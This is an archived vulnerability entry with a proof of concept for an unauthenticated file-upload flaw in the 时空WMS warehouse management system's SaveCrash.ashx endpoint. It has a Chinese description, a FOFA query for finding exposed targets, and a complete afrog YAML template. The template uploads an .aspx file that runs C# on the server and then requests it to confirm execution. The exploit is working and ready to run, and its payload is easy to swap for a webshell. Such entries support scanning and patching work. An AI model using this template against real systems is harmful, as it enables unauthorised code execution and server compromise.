---
title: 'shikong-wms-savecrash-fileupload: 时空WMS-仓储精细化管理系统 SaveCrash.ashx 文件上传'
cve: ''
severity: 高危
type: ''
vendor: ''
product: 时空WMS
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/shikong-wms-savecrash-fileupload.yaml
biupoc_url: https://poc.biu.life/ti/U6APidv2f7vK6OeYXK8NIp1TDroRc-a6KWYiXL3AAN2W_m4xrPOLCEqAYFiJxDS3or-_X2TWYkV0lwdpRsvnF07V46D7930IDasXs5aM0T7GA8hMUEOPtlR4YiEcmwRO4etAJbCD7P40fZQYdLA6wnJ4YkA3sC532yus
references:
- https://github.com/Nriver/wy876-POC/blob/main/%E6%97%B6%E7%A9%BAWMS/%E6%97%B6%E7%A9%BAWMS-%E4%BB%93%E5%82%A8%E7%B2%BE%E7%BB%86%E5%8C%96%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9FSaveCrash.ashx%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/3561226.html
- https://github.com/Sec-Fork/POC-20250106/blob/main/%E6%97%B6%E7%A9%BAWMS/%E6%97%B6%E7%A9%BAWMS-%E4%BB%93%E5%82%A8%E7%B2%BE%E7%BB%86%E5%8C%96%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9FSaveCrash.ashx%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- http://download.csdn.net/blog/column/12769155/144292182
- https://access.redhat.com/security/cve/cve-2025-2216
- https://www.ddpoc.com/DVB-2024-8517.html
---

# shikong-wms-savecrash-fileupload: 时空WMS-仓储精细化管理系统 SaveCrash.ashx 文件上传

> 数据来源：[BiuPoC](https://poc.biu.life/ti/U6APidv2f7vK6OeYXK8NIp1TDroRc-a6KWYiXL3AAN2W_m4xrPOLCEqAYFiJxDS3or-_X2TWYkV0lwdpRsvnF07V46D7930IDasXs5aM0T7GA8hMUEOPtlR4YiEcmwRO4etAJbCD7P40fZQYdLA6wnJ4YkA3sC532yus) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：时空WMS
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

时空WMS-仓储精细化管理系统 SaveCrash.ashx 接口存在文件上传漏洞，未经身份验证的攻击者可通过该漏洞在服务器端任意执行代码，写入后门，获取服务器权限，进而控制整个 web 服务器。fofa: body="SKControlKLForJson.ashx"

## PoC

```yaml
id: shikong-wms-savecrash-fileupload

info:
  name: 时空WMS-仓储精细化管理系统 SaveCrash.ashx 文件上传
  author: zan8in
  severity: critical
  verified: true
  description: |-
    时空WMS-仓储精细化管理系统 SaveCrash.ashx 接口存在文件上传漏洞，未经身份验证的攻击者可通过该漏洞在服务器端任意执行代码，写入后门，获取服务器权限，进而控制整个 web 服务器。
    fofa: body="SKControlKLForJson.ashx"
  reference:
    - https://mp.weixin.qq.com/s/G3GAAuun5KkVxFVqRrQr0Q
  tags: shikong,fileupload
  created: 2024/12/31

set:
  rboundary: randomLowercase(8)
  randbody: randomLowercase(32)
rules:
  r0:
    request:
      method: POST
      path: /crash/SaveCrash.ashx
      headers:
        Content-Type: multipart/form-data; boundary=----WebKitFormBoundary{{rboundary}}
      body: |
        ------WebKitFormBoundary{{rboundary}}
        Content-Disposition: form-data; name="file"; filename="{{username}}.aspx"
        Content-Type: text/plain

        <%@Page Language="C#"%><%Response.Write("{{randbody}}");System.IO.File.Delete(Request.PhysicalPath);%>
        ------WebKitFormBoundary{{rboundary}}--
    expression: response.status == 200 && response.body.bcontains(b'"Msg_code":"0"') && response.body.bcontains(b'"Msg_info":/crash/log/')
    output:
      search: '"\"Msg_info\":(?P<filename>.+).aspx".bsubmatch(response.body)'
      filename: search["filename"]
  r1:
    request:
      method: GET
      path: /{{filename}}.aspx
    expression: response.status == 200 && response.body.bcontains(bytes(randbody))
expression: r0() && r1()
```

独立文件：[`pocs/2025/2025_shikong-wms-savecrash-fileupload-时空wms-仓储精细化管理系统-savecrash-ashx-文件上传.yaml`](../../pocs/2025/2025_shikong-wms-savecrash-fileupload-时空wms-仓储精细化管理系统-savecrash-ashx-文件上传.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/shikong-wms-savecrash-fileupload.yaml
- https://github.com/Nriver/wy876-POC/blob/main/%E6%97%B6%E7%A9%BAWMS/%E6%97%B6%E7%A9%BAWMS-%E4%BB%93%E5%82%A8%E7%B2%BE%E7%BB%86%E5%8C%96%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9FSaveCrash.ashx%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/3561226.html
- https://github.com/Sec-Fork/POC-20250106/blob/main/%E6%97%B6%E7%A9%BAWMS/%E6%97%B6%E7%A9%BAWMS-%E4%BB%93%E5%82%A8%E7%B2%BE%E7%BB%86%E5%8C%96%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9FSaveCrash.ashx%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- http://download.csdn.net/blog/column/12769155/144292182
- https://access.redhat.com/security/cve/cve-2025-2216
- https://www.ddpoc.com/DVB-2024-8517.html
